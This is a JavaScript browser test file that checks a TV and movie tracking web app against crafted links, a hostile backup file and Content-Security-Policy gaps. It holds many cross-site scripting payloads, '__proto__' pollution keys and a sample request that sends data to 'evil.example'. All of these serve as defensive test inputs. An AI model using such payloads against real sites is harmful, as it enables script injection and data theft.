/* Security checks: crafted links, hostile backup files, Content-Security-Policy.
   Run: node tests/security.js */
const {openApp,seed,nav,sleep,day,ep,tvmEntry,check,main}=require('./lib');

const PWNED=()=>Object.keys(window).filter(k=>/^__x/.test(k));

main('security',async(browser,server)=>{
  /* ---- 1. a crafted preview link must not run code ---- */
  {
    const {ctx,page,log}=await openApp(browser,server,{tmdb:[
      [/\/movie\/550\b/,{id:550,title:'Fight Club',release_date:'1999-10-15',genres:[],videos:{results:[]},credits:{cast:[],crew:[]}}]]});
    await seed(page,{keys:{tmdb:'k',omdb:''}});
    await nav(page,"#/preview/x'),window.__xPreview=1,('/550",700);
    check('crafted link still opens a normal preview',(await page.textContent('.dt-title h1').catch(()=>''))==='Fight Club');
    const onclick=await page.getAttribute('.dt-body .cta','onclick').catch(()=>null);
    check('nothing from the link reaches the button',!!onclick&&!onclick.includes('__x'),onclick);
    await page.click('.dt-body .cta').catch(()=>{});await sleep(400);
    check('tapping the button runs no injected code',(await page.evaluate(PWNED)).length===0);
    await nav(page,"#/person/1');window.__xPerson=1;('");
    check('crafted person link runs no code',(await page.evaluate(PWNED)).length===0);
    check('no page errors (crafted links)',log.errors.length===0,log.errors);
    await ctx.close();
  }

  /* ---- 2. a hostile backup file must not run code, crash, or tamper with objects ---- */
  {
    const {ctx,page,log}=await openApp(browser,server,{tmdb:[
      [/\/person\/7\b/,{id:7,name:'Bad Person',biography:'<img src=x onerror=window.__xBio=1>',
        external_ids:{instagram_id:'"><img src=x onerror=window.__xIg=1>',twitter_id:"x' onclick='window.__xTw=1",imdb_id:'nm1'},
        combined_credits:{cast:[{media_type:'movie',id:5,title:'<img src=x onerror=window.__xCred=1>',release_date:'2001-01-01',popularity:1}],crew:[]}}]]});
    const bad={
      version:1,
      shows:{
        "1');window.__xId=1;('":{title:'<img src=x onerror=window.__xTitle=1>',followed:true},
        '300':{id:'300',title:'Quote " \' Show',followed:true,favorite:true},
        '__proto__':{id:'p',title:'proto'},
        '400':{id:'400',followed:true}
      },
      watched:{"1');window.__xId=1;('":{'1-1':{d:'2024-01-01 10:00:00',n:1}},'300':{'1-1':{d:'2024-02-01 10:00:00',n:'2"><b>'}},'400':{'1-1':{d:'2024-03-01',n:1}}},
      tvm:{'300':{mid:3,img:'x" onerror="window.__xImg=1',imgBig:'javascript:window.__xBig=1',
        status:'<b onmouseover=window.__xStatus=1>Running</b>',premiered:'2020"><img src=x onerror=window.__xPrem=1>',
        genres:['<img src=x onerror=window.__xGenre=1>'],network:'<img src=x onerror=window.__xNet=1>',
        eps:[{s:1,e:1,name:'<img src=x onerror=window.__xEp=1>',air:'2020-01-01',img:'"><img src=x onerror=window.__xEpImg=1>'},
             {s:'1"><img src=x onerror=window.__xS=1>',e:2,name:'two',air:'2020-01-08',img:''}],
        epsAt:Date.now(),trailer:'"><img src=x onerror=window.__xTr=1>',castv:2,
        cast:[{n:'<img src=x onerror=window.__xCast=1>',c:'role',pid:'1);window.__xPid=1;(',img:'javascript:alert(1)'}]}},
      movies:{'m1':{id:'m1',title:'<svg onload=window.__xMovie=1>',status:'watched',watchDate:'<img src=x onerror=window.__xWd=1>',
        releaseDate:'1999-01-01',history:['<img src=x onerror=window.__xHist=1>']},
        'm2':{id:'m2',status:'watchlist'}},
      epRatings:[{show:'<img src=x onerror=window.__xEr=1>',s:1,e:1,v:4}],
      movieRatings:{'__proto__':5,'m1':'<img src=x onerror=window.__xMr=1>'},
      prefs:{name:'<img src=x onerror=window.__xName=1>',region:'XX',services:['<img src=x onerror=window.__xSvc=1>'],
        linkPick:{'__proto__':'x'},listView:'list'}
    };
    await page.evaluate(async b=>{await importJSON(new File([JSON.stringify(b)],'b.json'))},bad);
    await sleep(500);
    const st=await page.evaluate(()=>({
      ids:Object.keys(S.shows),
      proto:Object.getPrototypeOf(S.shows)===Object.prototype&&Object.getPrototypeOf(S.movieRatings)===Object.prototype,
      untitled:S.shows['400']?.title,m2:S.movies.m2?.title,region:S.prefs.region,
      weirdWatched:Object.entries(S.watched).filter(([k])=>k.startsWith('x_')).map(([,w])=>Object.keys(w).length),
      img:S.tvm['300']?.img,n:S.watched['300']?.['1-1']?.n}));
    check('backup imports the valid parts',st.ids.includes('300')&&st.ids.includes('400'),st.ids);
    check('odd show id is replaced by a safe one, episodes kept',st.ids.some(i=>/^x_[\w-]+$/.test(i))&&st.weirdWatched[0]===1,st);
    check('__proto__ keys are dropped, objects untouched',st.proto&&!st.ids.includes('p'),st);
    check('missing titles become "Untitled"',st.untitled==='Untitled'&&st.m2==='Untitled',st);
    check('unknown region is ignored',st.region==='SA',st.region);
    check('bad image URL is removed on import',st.img==='',st.img);
    check('watch counts become numbers',st.n===2,st.n);
    // visit every screen that shows this data
    const showIds=await page.evaluate(()=>Object.keys(S.shows));
    for(const h of ['#/home','#/list','#/stats','#/gear','#/search']){await nav(page,h)}
    await page.evaluate(()=>{setLView('grid')});await sleep(200);
    for(const id of showIds){await nav(page,'#/show/'+encodeURIComponent(id))}
    await nav(page,'#/movie/m1');await nav(page,'#/movie/m2');
    await page.evaluate(()=>{S.keys.tmdb='k'});await nav(page,'#/person/7',700);
    // also tap things that use ids in their handlers
    await nav(page,'#/show/300');
    await page.click('.ep').catch(()=>{});await sleep(200);
    await page.click('.iconbtn >> nth=1').catch(()=>{});await sleep(200);
    const pw=await page.evaluate(PWNED);
    check('no injected code ran on any screen',pw.length===0,pw);
    const html=await page.evaluate(()=>document.body.innerHTML);
    check('hostile markup shows as text, not tags',!/<img src="?x"? onerror/i.test(html));
    check('no page errors (hostile backup)',log.errors.length===0,log.errors);
    await ctx.close();
  }

  /* ---- 3. Content-Security-Policy: no violations in normal use, outside hosts blocked ---- */
  {
    const {ctx,page,log}=await openApp(browser,server,{
      tmdb:[[/\/trending\//,{results:[{media_type:'movie',id:9,title:'Sugg',poster_path:'/p.jpg',release_date:'2024-01-01'}],total_pages:1}],
            [/\/person\/7\b/,{id:7,name:'P',profile_path:'/a.jpg',external_ids:{},combined_credits:{cast:[],crew:[]}}],
            [/\/movie\/9\b/,{id:9,title:'Sugg',poster_path:'/p.jpg',backdrop_path:'/b.jpg',videos:{results:[]},credits:{cast:[],crew:[]}}]],
      tvm:[[/\/shows\/1\/episodes/,[{season:1,number:1,name:'Pilot',airdate:'2020-01-01',image:{medium:'https://static.tvmaze.com/e.jpg'}}]]]});
    await seed(page,{keys:{tmdb:'k',omdb:''},
      shows:{'100':{id:'100',title:'Severance',followed:true,favorite:true,userStatus:null,addedAt:'2024-01-01',archived:false}},
      tvm:{'100':tvmEntry(1,[ep(1,1,'2020-01-01'),ep(1,2,day(5))],{imgBig:'https://static.tvmaze.com/b.jpg'})},
      watched:{'100':{'1-1':{d:'2024-01-01 10:00:00',n:1}}},
      movies:{'tmdb_9':{id:'tmdb_9',title:'Sugg',tmdbId:9,status:'watched',watchDate:'2024-02-02',releaseDate:'2024-01-01',runtime:100,rewatch:0}},
      prov:{'s100':{v:2,r:{SA:{link:'https://www.themoviedb.org/tv/1/watch',p:[{n:'Netflix',l:'https://image.tmdb.org/t/p/w45/n.jpg'}]}}}}});
    for(const h of ['#/home','#/list','#/search','#/gear','#/stats','#/show/100','#/movie/tmdb_9','#/preview/movie/9','#/person/7'])await nav(page,h,500);
    const v=await page.evaluate(()=>window.__csp||[]);
    check('no CSP violations on any screen',v.length===0,v);
    await page.evaluate(()=>{fetch('https://evil.example/steal').catch(()=>{});new Image().src='https://evil.example/x.png'});
    await sleep(400);
    const v2=await page.evaluate(()=>window.__csp||[]);
    check('CSP blocks sending data to other sites',v2.some(x=>x.startsWith('connect-src'))&&v2.some(x=>x.startsWith('img-src')),v2);
    check('no page errors (CSP run)',log.errors.length===0,log.errors);
    await ctx.close();
  }
});
